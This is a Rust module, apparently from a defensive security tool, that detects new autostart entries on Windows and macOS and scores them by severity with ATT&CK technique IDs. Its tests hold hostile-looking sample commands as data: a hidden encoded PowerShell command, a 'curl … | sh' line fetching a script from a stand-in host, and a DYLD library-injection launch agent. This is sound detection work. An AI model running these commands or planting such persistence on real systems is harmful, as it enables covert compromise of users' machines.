//! 新增启动项实时提醒（对标火绒「启动项防护」、360「开机启动拦截」、Sysinternals Autoruns 对比）
//! / New autostart entry watch
//!
//! 定期对比 Run / RunOnce 注册表、启动文件夹、计划任务，发现新增项：
//! - 命令本身是攻击手法（PowerShell 编码 / 下载执行、mshta 远程脚本…）：严重
//! - 程序位于临时 / 公共目录、快捷方式调用命令行：高危
//! - 其余新增项：中危提醒，告诉用户「有程序把自己加进了开机启动」
//! - 系统目录下的微软计划任务（系统更新常会新增）只记日志
//!
//! 基线持久化到数据目录，程序没运行期间新增的启动项下次启动也能发现。


use crate::domain::Severity;

/// 一个启动项
#[derive(Clone, Debug, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct StartupItem {
    /// 位置：如 `HKCU\Run`、`启动文件夹`、`计划任务`
    pub location: String,
    pub name: String,
    pub command: String,
    /// 文件类启动项（启动文件夹、launchd plist）的文件路径；注册表 / 计划任务为空
    #[serde(default)]
    pub path: String,
}

impl StartupItem {
    pub fn key(&self) -> String {
        format!("{}|{}|{}", self.location, self.name, self.command)
    }

    /// 本软件自己的启动项（不允许在启动项管理里禁用）
    pub fn is_self(&self) -> bool {
        let l = format!("{} {}", self.name, self.command).to_ascii_lowercase();
        l.contains("ransom-guard") || l.contains("ransomguard") || l.contains("ransom guard")
    }

    /// 列表里展示的风险：命令本身可疑时返回（级别, 原因）
    pub fn risk(&self) -> Option<(Severity, &'static str)> {
        if self.location == "启动文件夹" && self.command.starts_with("快捷方式调用 ") {
            return Some((Severity::High, "快捷方式调用命令行"));
        }
        super::autostart::command_risk(&self.command).map(|(c, why)| (if c { Severity::Critical } else { Severity::High }, why))
    }
}

/// 解析 `schtasks /query /xml ONE` 输出：每个任务前有 `<!-- \路径\名称 -->` 注释；禁用的任务跳过
pub fn parse_schtasks_xml(text: &str) -> Vec<StartupItem> {
    let mut out = Vec::new();
    let mut rest = text;
    while let Some(i) = rest.find("<!--") {
        let after = &rest[i + 4..];
        let Some(j) = after.find("-->") else { break };
        let name = after[..j].trim().to_string();
        let body_end = after.find("</Task>").map(|k| k + 7).unwrap_or(after.len());
        let body = &after[j + 3..body_end.max(j + 3)];
        rest = &after[body_end.max(j + 3)..];
        if !name.starts_with('\\') || settings_disabled(body) {
            continue;
        }
        for exec in body.split("<Exec>").skip(1) {
            let exec = exec.split("</Exec>").next().unwrap_or("");
            let cmd = tag(exec, "Command");
            if cmd.is_empty() {
                continue;
            }
            let args = tag(exec, "Arguments");
            let command = if args.is_empty() { cmd } else { format!("{cmd} {args}") };
            out.push(StartupItem { location: "计划任务".into(), name: name.clone(), command, path: String::new() });
        }
    }
    out
}

fn settings_disabled(body: &str) -> bool {
    body.split("<Settings>").nth(1).and_then(|s| s.split("</Settings>").next()).is_some_and(|s| tag(s, "Enabled").eq_ignore_ascii_case("false"))
}

fn tag(s: &str, name: &str) -> String {
    let (open, close) = (format!("<{name}>"), format!("</{name}>"));
    let Some(i) = s.find(&open) else { return String::new() };
    let v = &s[i + open.len()..];
    let v = v.split(&close).next().unwrap_or("");
    v.trim().replace("&quot;", "\"").replace("&apos;", "'").replace("&lt;", "<").replace("&gt;", ">").replace("&amp;", "&")
}

/// macOS 冷门驻留点（对标 KnockKnock）：正常软件几乎不用，新增一条就值得高危提醒
pub const LOGIN_HOOK: &str = "登录钩子";
pub const EMOND: &str = "emond 规则";
pub const STARTUP_ITEMS: &str = "旧式启动项";
/// 文件夹操作（Folder Actions）：往某个文件夹放入文件时自动执行 AppleScript，用户级、无需管理员
pub const FOLDER_ACTIONS: &str = "文件夹操作脚本";

/// macOS 后台登录项（系统设置 → 通用 → 登录项里的「允许在后台」）：App 通过 SMAppService 把助手注册进
/// 后台任务管理（BTM），文件在 App 包里而不在 LaunchAgents 目录，文件监控看不到；按有无开发者签名分开
pub const BTM: &str = "后台登录项";
pub const BTM_UNSIGNED: &str = "后台登录项（无开发者签名）";

/// 是否只有 root 能完整读取的 macOS 驻留点（由守护进程比对）
pub fn is_root_item(item: &StartupItem) -> bool {
    matches!(item.location.as_str(), LOGIN_HOOK | EMOND | STARTUP_ITEMS | BTM | BTM_UNSIGNED)
}

/// 解析 `sfltool dumpbtm`：每条记录以 `#序号:` 开头，下面是 `键: 值` 行。
/// 只取已启用的登录项 / 代理 / 守护进程；legacy（LaunchAgents 目录里的 plist）已由文件监控覆盖，苹果自带的跳过
pub fn parse_dumpbtm(text: &str) -> Vec<StartupItem> {
    let mut out: Vec<StartupItem> = Vec::new();
    let mut rec: Vec<(String, String)> = Vec::new();
    let flush = |rec: &mut Vec<(String, String)>, out: &mut Vec<StartupItem>| {
        if let Some(item) = btm_record(rec) {
            if !out.contains(&item) {
                out.push(item);
            }
        }
        rec.clear();
    };
    for line in text.lines() {
        let t = line.trim();
        if t.starts_with('#') && t.ends_with(':') && t[1..t.len() - 1].chars().all(|c| c.is_ascii_digit()) {
            flush(&mut rec, &mut out);
        } else if let Some((k, v)) = t.split_once(": ") {
            rec.push((k.trim().to_string(), v.trim().to_string()));
        }
    }
    flush(&mut rec, &mut out);
    out
}

fn btm_record(rec: &[(String, String)]) -> Option<StartupItem> {
    let get = |k: &str| rec.iter().find(|(key, _)| key == k).map(|(_, v)| v.as_str()).filter(|v| !v.is_empty() && *v != "(null)");
    let kind = get("Type")?.to_ascii_lowercase();
    if kind.contains("legacy") || !["login item", "agent", "daemon"].iter().any(|k| kind.contains(k)) {
        return None;
    }
    let enabled = get("Disposition").is_some_and(|d| d.trim_start_matches('[').split([',', ']']).any(|w| w.trim() == "enabled"));
    let ident = get("Identifier").unwrap_or_default();
    let team = get("Team Identifier");
    if !enabled || team == Some("Apple") || ident.trim_start_matches(|c: char| c.is_ascii_digit() || c == '.').starts_with("com.apple.") {
        return None;
    }
    let command = get("Executable Path")
        .map(str::to_string)
        .or_else(|| get("URL").map(|u| u.trim_start_matches("file://").replace("%20", " ")))?;
    let name = get("Name").or(get("Parent Identifier")).unwrap_or(ident).to_string();
    let location = if team.is_some() { BTM } else { BTM_UNSIGNED };
    Some(StartupItem { location: location.into(), name, command, path: String::new() })
}

/// 新增启动项的判定：None 表示只记日志
/// launchd plist 的启动命令：Program / ProgramArguments，前面带上 plist 设置的 `DYLD_*` 环境变量
/// （`DYLD_INSERT_LIBRARIES=/x.dylib /usr/bin/foo`），让注入藏在环境变量里的驻留也能被看见、被基线比对
pub fn launchd_command(v: &serde_json::Value) -> String {
    let args: Vec<&str> = v.get("ProgramArguments").and_then(|x| x.as_array()).map(|a| a.iter().filter_map(|s| s.as_str()).collect()).unwrap_or_default();
    let program = v.get("Program").and_then(|x| x.as_str());
    let command = match program {
        Some(p) if args.len() > 1 => format!("{p} {}", args[1..].join(" ")),
        Some(p) => p.to_string(),
        None => args.join(" "),
    };
    let mut env: Vec<String> = v
        .get("EnvironmentVariables")
        .and_then(|x| x.as_object())
        .map(|m| m.iter().filter(|(k, _)| k.starts_with("DYLD_")).filter_map(|(k, val)| val.as_str().map(|s| format!("{k}={s}"))).collect())
        .unwrap_or_default();
    env.sort();
    env.push(command);
    env.join(" ")
}

/// 命令前缀里的 `DYLD_*=` 环境变量交给动态库注入判定，取最高风险；被持久化的注入至少按高危
fn injected_env(command: &str) -> Option<(Severity, String)> {
    let env: Vec<String> = command.split(' ').take_while(|t| t.starts_with("DYLD_") && t.contains('=')).map(String::from).collect();
    let worst = super::dyld_inject::judge(&env, |lib| std::path::Path::new(lib).exists()).into_iter().max_by_key(|i| i.severity.weight())?;
    let severity = if worst.severity == Severity::Critical { Severity::Critical } else { Severity::High };
    Some((severity, format!("启动项通过 {} 给程序注入 {}：{}", worst.variable, worst.library, worst.why)))
}

pub fn assess(item: &StartupItem) -> Option<(Severity, String)> {
    if let Some(found) = injected_env(&item.command) {
        return Some(found);
    }
    if let Some((sev, why)) = item.risk() {
        return Some((sev, why.to_string()));
    }
    let rare = match item.location.as_str() {
        LOGIN_HOOK => Some("登录 / 注销时以管理员身份自动执行，现代软件已不再使用这种方式"),
        EMOND => Some("系统事件触发时以管理员身份执行命令，是已知的隐蔽驻留手法"),
        STARTUP_ITEMS => Some("开机以管理员身份运行的旧式启动项，新系统已弃用"),
        BTM_UNSIGNED => Some("没有开发者签名的程序注册成了后台登录项"),
        FOLDER_ACTIONS => Some("文件夹里出现新文件时会自动执行这个脚本，正常软件几乎不用，是已知的隐蔽驻留手法"),
        _ => None,
    };
    if let Some(why) = rare {
        return Some((Severity::High, why.into()));
    }
    let l = item.command.to_ascii_lowercase().replace('/', "\\");
    let system = l.trim_start_matches('"').starts_with("c:\\windows\\") || l.starts_with("%windir%") || l.starts_with("%systemroot%");
    if item.location == "计划任务" && item.name.starts_with("\\Microsoft\\") && system {
        return None;
    }
    Some((Severity::Medium, "有程序把自己加入了开机启动".into()))
}

pub fn title(item: &StartupItem, sev: Severity) -> String {
    let what = if item.location == "计划任务" { "计划任务" } else { "启动项" };
    if matches!(sev, Severity::High | Severity::Critical) { format!("新增可疑{what}：{}", item.name) } else { format!("新增{what}：{}", item.name) }
}

/// `outcome`：自动处置结果（已禁用 / 失败原因）；None 表示未处置
pub fn detail(item: &StartupItem, why: &str, outcome: Option<&str>) -> String {
    let tail = match outcome {
        Some(o) => format!("{why}；{o}"),
        None => format!("{why}；若不是你刚安装的软件，可在「安全工具 → 启动项」中禁用"),
    };
    format!("{} | 位置 {} | 命令 {}。{tail}", item.name, item.location, crate::util::text::truncate(&item.command, 240))
}

/// 注册表启动项的完整键路径，如 `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
pub fn registry_path(location: &str) -> Option<String> {
    let (root, rest) = location.split_once('\\')?;
    if root != "HKCU" && root != "HKLM" {
        return None;
    }
    let wow = rest.ends_with(" (32 位)");
    let leaf = rest.trim_end_matches(" (32 位)");
    if leaf != "Run" && leaf != "RunOnce" {
        return None;
    }
    let base = if root == "HKCU" { "Software" } else { "SOFTWARE" };
    let mid = if wow { "\\WOW6432Node" } else { "" };
    Some(format!("{root}\\{base}{mid}\\Microsoft\\Windows\\CurrentVersion\\{leaf}"))
}

pub fn attack(item: &StartupItem) -> Vec<String> {
    let t = match item.location.as_str() {
        "计划任务" => "T1053.005",
        LOGIN_HOOK => "T1037.002",
        EMOND => "T1546.014",
        STARTUP_ITEMS => "T1037.005",
        BTM | BTM_UNSIGNED => "T1547.015",
        FOLDER_ACTIONS => "T1546.015",
        _ => "T1547.001",
    };
    let mut out = vec![t.to_string()];
    if injected_env(&item.command).is_some() {
        out.push("T1574.006".into());
    }
    out
}

impl super::baseline::Keyed for StartupItem {
    fn key(&self) -> String {
        StartupItem::key(self)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn launchd_env_injection_is_visible_and_flagged() {
        let v = serde_json::json!({
            "Label": "com.update.helper",
            "ProgramArguments": ["/usr/bin/true", "--daemon"],
            "EnvironmentVariables": { "PATH": "/usr/bin", "DYLD_INSERT_LIBRARIES": "/tmp/.x/hook.dylib" }
        });
        let command = launchd_command(&v);
        assert_eq!(command, "DYLD_INSERT_LIBRARIES=/tmp/.x/hook.dylib /usr/bin/true --daemon");
        let item = StartupItem { location: "用户启动代理".into(), name: "com.update.helper".into(), command, path: String::new() };
        let (sev, why) = assess(&item).unwrap();
        assert_eq!(sev, Severity::Critical);
        assert!(why.contains("hook.dylib"), "{why}");
        assert!(attack(&item).contains(&"T1574.006".to_string()));

        let plain = serde_json::json!({ "Program": "/usr/bin/true", "EnvironmentVariables": { "LANG": "C" } });
        assert_eq!(launchd_command(&plain), "/usr/bin/true");
        let item = StartupItem { location: "用户启动代理".into(), name: "x".into(), command: launchd_command(&plain), path: String::new() };
        assert_eq!(assess(&item).unwrap().0, Severity::Medium);
    }

    const XML: &str = r#"<?xml version="1.0" encoding="UTF-16"?>
<!-- \Microsoft\Windows\Defrag\ScheduledDefrag -->
<Task version="1.4" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Settings><Enabled>true</Enabled></Settings>
  <Actions Context="LocalSystem"><Exec><Command>%windir%\system32\defrag.exe</Command><Arguments>-c -h -o</Arguments></Exec></Actions>
</Task>
<!-- \OneDrive Standalone Update Task -->
<Task version="1.2">
  <Actions><Exec><Command>%localappdata%\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe</Command></Exec></Actions>
</Task>
<!-- \Updater -->
<Task version="1.2">
  <Actions><Exec><Command>powershell.exe</Command><Arguments>-w hidden -enc SQBFAFgA &amp; exit</Arguments></Exec></Actions>
</Task>
<!-- \Old -->
<Task version="1.2">
  <Settings><Enabled>false</Enabled></Settings>
  <Actions><Exec><Command>C:\old.exe</Command></Exec></Actions>
</Task>
"#;

    #[test]
    fn parses_tasks_and_skips_disabled() {
        let items = parse_schtasks_xml(XML);
        let names: Vec<&str> = items.iter().map(|i| i.name.as_str()).collect();
        assert_eq!(names, ["\\Microsoft\\Windows\\Defrag\\ScheduledDefrag", "\\OneDrive Standalone Update Task", "\\Updater"]);
        assert_eq!(items[0].command, "%windir%\\system32\\defrag.exe -c -h -o");
        assert!(items[2].command.ends_with("-enc SQBFAFgA & exit"), "XML 转义还原");
    }

    #[test]
    fn severity_by_command() {
        let items = parse_schtasks_xml(XML);
        assert!(assess(&items[0]).is_none(), "微软系统任务只记日志");
        assert_eq!(assess(&items[1]).unwrap().0, Severity::Medium);
        assert_eq!(assess(&items[2]).unwrap().0, Severity::Critical);
        let temp = StartupItem { location: "HKCU\\Run".into(), name: "svc".into(), command: r"C:\Users\a\AppData\Local\Temp\svc.exe".into(), path: String::new() };
        assert_eq!(assess(&temp).unwrap().0, Severity::High);
        assert!(title(&temp, Severity::High).contains("可疑启动项"));
        let lnk = StartupItem { location: "启动文件夹".into(), name: "x.lnk".into(), command: "快捷方式调用 cmd.exe".into(), path: String::new() };
        assert_eq!(assess(&lnk).unwrap().0, Severity::High);
    }

    #[test]
    fn mac_rare_persistence_is_high() {
        for (loc, tid) in [(LOGIN_HOOK, "T1037.002"), (EMOND, "T1546.014"), (STARTUP_ITEMS, "T1037.005")] {
            let it = StartupItem { location: loc.into(), name: "x".into(), command: "/Users/Shared/.u/run".into(), path: String::new() };
            assert_eq!(assess(&it).unwrap().0, Severity::High, "{loc}");
            assert_eq!(attack(&it), vec![tid.to_string()]);
        }
        let net = StartupItem { location: LOGIN_HOOK.into(), name: "LoginHook".into(), command: "curl -s http://x/a | sh".into(), path: String::new() };
        assert_eq!(assess(&net).unwrap().0, Severity::Critical);
    }

    const DUMPBTM: &str = "========================
 Records for UID 501 : 4B7C2D1E-0000-0000-0000-000000000000
========================

 ServiceManagement Background Items:
 #1:
                 UUID: 1A
                 Name: Docker
       Developer Name: Docker Inc
      Team Identifier: 9BNSXJN65R
                 Type: legacy daemon (0x10010)
          Disposition: [enabled, allowed, visible, notified] (0xb)
           Identifier: com.docker.vmnetd
                  URL: file:///Library/LaunchDaemons/com.docker.vmnetd.plist
      Executable Path: /Library/PrivilegedHelperTools/com.docker.vmnetd
 #2:
                 UUID: 2B
                 Name: Rectangle
       Developer Name: Ryan Hanson
      Team Identifier: XSYZ3E4B7D
                 Type: login item (0x4)
          Disposition: [enabled, allowed, visible, notified] (0xb)
           Identifier: 4.com.knollsoft.Rectangle.Launcher
                  URL: file:///Applications/Rectangle.app/Contents/Library/LoginItems/Launcher.app/
 #3:
                 UUID: 3C
                 Name: updater
      Team Identifier: (null)
                 Type: agent (0x8)
          Disposition: [enabled, allowed, visible, notified] (0xb)
           Identifier: 8.com.sys.updater
                  URL: file:///Users/demo/Library/Application%20Support/.u/agent.plist
      Executable Path: /Users/demo/Library/Application Support/.u/agent
 #4:
                 UUID: 4D
                 Name: Old Helper
      Team Identifier: AAAAAAAAAA
                 Type: login item (0x4)
          Disposition: [disabled, allowed, visible, notified] (0xa)
           Identifier: 4.com.old.helper
 #5:
                 UUID: 5E
                 Name: Safari
      Team Identifier: Apple
                 Type: login item (0x4)
          Disposition: [enabled, allowed, visible, notified] (0xb)
           Identifier: 4.com.apple.Safari.helper
";

    #[test]
    fn dumpbtm_keeps_enabled_non_legacy_third_party() {
        let items = parse_dumpbtm(DUMPBTM);
        assert_eq!(items.len(), 2, "{items:?}");
        assert_eq!(items[0].location, BTM);
        assert_eq!(items[0].command, "/Applications/Rectangle.app/Contents/Library/LoginItems/Launcher.app/");
        assert_eq!(assess(&items[0]).unwrap().0, Severity::Medium);
        assert_eq!(items[1].location, BTM_UNSIGNED);
        assert_eq!(items[1].command, "/Users/demo/Library/Application Support/.u/agent");
        assert_eq!(assess(&items[1]).unwrap().0, Severity::High);
        assert!(items.iter().all(is_root_item));
        assert_eq!(attack(&items[1]), vec!["T1547.015".to_string()]);
    }

    #[test]
    fn registry_paths() {
        assert_eq!(registry_path("HKCU\\Run").as_deref(), Some("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"));
        assert_eq!(registry_path("HKLM\\Run (32 位)").as_deref(), Some("HKLM\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run"));
        assert!(registry_path("计划任务").is_none());
        assert!(registry_path("HKCU\\Winlogon").is_none());
    }

    #[test]
    fn baseline_persists_and_reports_new_only() {
        use super::super::baseline::Baseline;
        let path = std::env::temp_dir().join(format!("rg-startup-{}/baseline.json", std::process::id()));
        let _ = std::fs::remove_file(&path);
        let a = StartupItem { location: "HKCU\\Run".into(), name: "A".into(), command: "a.exe".into(), path: String::new() };
        let b = StartupItem { location: "HKCU\\Run".into(), name: "B".into(), command: "b.exe".into(), path: String::new() };
        let mut bl = Baseline::load(path.clone());
        assert!(bl.diff(&[a.clone()]).is_empty(), "首次运行只建基线");
        // 程序重启后基线还在：期间新增的 B 能被发现
        let mut bl = Baseline::load(path.clone());
        assert_eq!(bl.diff(&[a.clone(), b.clone()]), vec![b.clone()]);
        assert!(bl.diff(&[a.clone(), b.clone()]).is_empty());
        // 命令被改也算新增
        let b2 = StartupItem { command: "evil.exe".into(), ..b };
        assert_eq!(bl.diff(&[a, b2.clone()]), vec![b2]);
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }
}
